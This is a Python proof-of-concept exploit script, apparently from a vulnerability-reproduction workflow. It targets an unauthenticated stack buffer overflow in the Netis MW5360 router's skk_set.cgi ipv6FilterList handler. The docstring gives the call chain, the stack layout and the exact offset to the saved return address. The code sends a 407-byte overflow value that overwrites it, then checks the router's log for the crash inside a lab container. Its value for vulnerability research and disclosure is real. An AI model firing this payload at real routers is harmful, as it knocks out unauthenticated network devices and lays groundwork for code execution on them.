#!/usr/bin/env python3
"""VULN-mw5360-38 - Netis MW5360 V1.0.1.7563 unauthenticated stack buffer
overflow in the skk_set.cgi ipv6FilterList `host` handler (CWE-121).

Reachability (all unauthenticated):
  POST /cgi-bin/skk_set.cgi  ipv6FilterList=add  ->  skk_set (0x419790) ->
  loop_set (0x4193b4) -> setTblList (0x41653c) -> loop_setTbl (0x41552c).
  The top-level MIB entry ipv6FilterList (type 30, list) points at a sub-table
  whose field `host` has type 11 (offset 0x21, size 34, stride 34).

  The type-11 branch of loop_setTbl (0x416118) parses the form value with
      sscanf(value, "%d,%s", $fp+0x174, $fp+0x40)          # 0x416134
  The destination $fp+0x40 is the shared 0x100-byte stack buffer cleared at
  function entry (memset 0x415550..0x415564); the format has no field width,
  so a value longer than 0x100 bytes overflows up the stack towards the saved
  registers:
      $fp+0x40   input buffer (0x100)
      $fp+0x1cc  saved $s0
      $fp+0x1d0  saved $fp
      $fp+0x1d4  saved $ra      <- 404 bytes from $fp+0x40
      $fp+0x1d8  spilled arg0 (ctx)
  The front-end builds host as "<rule>,<addr>/<prefix>" (js/access_control.js),
  e.g. "1,::/128".

Trigger value used here: "1," + "A"*400 + "/64" + "A"*4 (the %s string is 407
bytes).  sscanf writes 407 bytes at $fp+0x40 and a NUL at the next byte
($fp+0x1d7), so the saved $ra becomes 0x00414141 (0x1d4..0x1d6 = 'A',
0x1d7 = 0) and $fp/$s0 become 'A'x4.  The '/' keeps the strchr(buf,'/') at
0x416148 non-NULL, so execution reaches the epilogue that restores $ra.

Observable (control -> trigger):
  control: ipv6FilterList=add & host=1,::/128 -> HTTP 200 ["SUCCESS"], the
           following GET skk_get.cgi?app=all shows "host":"1 ::/128",
           boa.log clean.
  trigger: ipv6FilterList=add & host=<407-byte value> -> HTTP 200 empty body,
           /var/log/boa.log gains './skk_set.cgi(segv_handler+0x40)[0x4071d0]';
           next skk_set.cgi request -> ["LOCK"] (dead CGI's lock file), which
           clears after a few attempts; boa stays alive (GET /login.html 200).

Scope note: the same loop_setTbl function also has a separate unbounded
sscanf "%d,%[^,],%[^,]" on the `srcHost`/`destHost` fields of ipFilterList
(type 12, sscanf at 0x41620c, buffers $fp+0x150/$fp+0x160), already tracked in
this delivery as CVE-2026-76071.  This entry is the distinct type-11 `host`
site (different format string, different buffer, different sub-table).

Checks (all must hold for PASS):
  1. baseline: boa.log has no segv_handler line
  2. unauthenticated context: skk_get routerState reports login_flag=0
  3. control: ipv6FilterList=add & host=1,::/128 -> ["SUCCESS"], no segv
  4. control readback: GET skk_get.cgi?app=all contains "host":"1 ::/128"
  5. trigger: ipv6FilterList=add & host=1,<407-byte value> -> not ["SUCCESS"]
     (HTTP 200 empty body: the CGI dies before printing its status)
  6. evidence: boa.log gains "./skk_set.cgi(segv_handler+0x40)[0x4071d0]"
  7. post-crash: next skk_set.cgi request returns ["LOCK"]
  8. after the lock clears: the benign request returns ["SUCCESS"] again
  9. boa is still alive (GET /login.html -> 200)
 10. static: /bin/netis.cgi.mips has the "%d,%s" format, libapmib.so and
     js/access_control.js name ipv6FilterList

Usage:
    python3 poc/vuln-mw5360-38-stkof-ipv6filterlist-host.py --target http://127.0.0.1:56521
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-38-stkof-ipv6filterlist-host.py --target 127.0.0.1 --port 56521
"""
import argparse
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?app=routerState"
ALL_QUERY = "/cgi-bin/skk_get.cgi?app=all"
SEGV_MARK = "skk_set.cgi(segv_handler"
BENIGN_HOST = "1,::/128"
# 407-byte %s string: 400 x 'A', '/64', 4 x 'A' -> saved $ra = 0x00414141
TRIGGER_HOST = "1," + "A" * 400 + "/64" + "A" * 4


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        return r.returncode, ((r.stdout or b"") + (r.stderr or b"")).decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def ipv6filter_post(base, host_value, timeout=20):
    """POST the ipv6FilterList=add request the front-end builds."""
    params = [("ipv6FilterList", "add"), ("rule", "1"), ("host", host_value),
              ("proto", "3"), ("day", "127"), ("time", "0:00-23:59")]
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


def contains_count(container, needle, path):
    rc, out = dexe(container, f"grep -ac {needle} {path} 2>/dev/null || echo 0")
    try:
        return int(out.strip().splitlines()[-1])
    except Exception:
        return -1


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline: no segv record yet -------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0, f"segv_count={n0}")

    # --- 2. unauthenticated context -----------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control: short valid host ----------------------------------------
    st, body = ipv6filter_post(base, BENIGN_HOST)
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: ipv6FilterList=add host=1,::/128 -> [\"SUCCESS\"] and no segv",
               st == 200 and '"SUCCESS"' in body and n1 == n0,
               f"HTTP {st} body={body[:60]!r} segv_count {n0}->{n1}")

    # --- 4. control readback --------------------------------------------------
    st, body = http_request(f"{base}{ALL_QUERY}")
    checks.add("control readback: skk_get.cgi?app=all shows the new entry host \"1 ::/128\"",
               st == 200 and '"host":"1 ::/128"' in body,
               f"HTTP {st} len={len(body)} has_host={'\"host\":\"1 ::/128\"' in body}")

    # --- 5. trigger: 407-byte host value --------------------------------------
    st, body = ipv6filter_post(base, TRIGGER_HOST)
    print(f"trigger host=1,<400 x A + /64 + 4 x A> -> HTTP {st} body={body[:60]!r}")
    checks.add("trigger: host=1,<407-byte value> does not return [\"SUCCESS\"] "
               "(CGI dies mid-request)",
               not (st == 200 and '"SUCCESS"' in body),
               f"HTTP {st} body={body[:80]!r}")

    # --- 6. trigger evidence: segv_handler line in boa.log --------------------
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    tail = " | ".join(log2.strip().splitlines()[-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n2 > n1 and SEGV_MARK in log2,
               f"segv_count {n1}->{n2} tail={tail[:200]}")

    # --- 7. post-crash state: the dead CGI left the global lock behind --------
    st, body = ipv6filter_post(base, BENIGN_HOST)
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body, f"HTTP {st} body={body[:80]!r}")

    # --- 8. control after the lock clears --------------------------------------
    got_success = False
    ctrl_resp = ""
    for i in range(10):
        st, body = ipv6filter_post(base, BENIGN_HOST)
        ctrl_resp = f"{st} {body.strip()[:40]!r}"
        if st == 200 and '"SUCCESS"' in body:
            got_success = True
            break
    log3 = boa_log(container)
    n3 = log3.count("segv_handler")
    checks.add("control after lock clears: short host -> [\"SUCCESS\"], no new segv",
               got_success and n3 == n2, f"resp={ctrl_resp} segv_count {n2}->{n3}")

    # --- 9. boa is still alive --------------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200, f"HTTP {st}")

    # --- 10. static: format string and field name present ----------------------
    c_fmt = contains_count(container, "'%d,%s'", "/bin/netis.cgi.mips")
    c_mib = contains_count(container, "'ipv6FilterList'", "/lib/libapmib.so")
    c_js = contains_count(container, "'ipv6FilterList'", "/var/web/js/access_control.js")
    checks.add("static: netis.cgi.mips has the '%d,%s' sscanf format, libapmib.so and "
               "access_control.js name ipv6FilterList",
               c_fmt > 0 and c_mib > 0 and c_js > 0,
               f"fmt_lines={c_fmt} mib_lines={c_mib} js_lines={c_js}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi ipv6FilterList=add host=1,<400 x A + /64 + 4 x A> "
          "(407-byte %s string) crashed netis.cgi in loop_setTbl type 11 (sscanf '%d,%s' at 0x416134 "
          "into $fp+0x40 0x100 buffer, $ra at +404): HTTP 200 empty body, boa.log gained "
          "'./skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> [\"LOCK\"]; "
          f"control host=1,::/128 -> [\"SUCCESS\"] and json host \"1 ::/128\", no segv; login_flag={lf}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
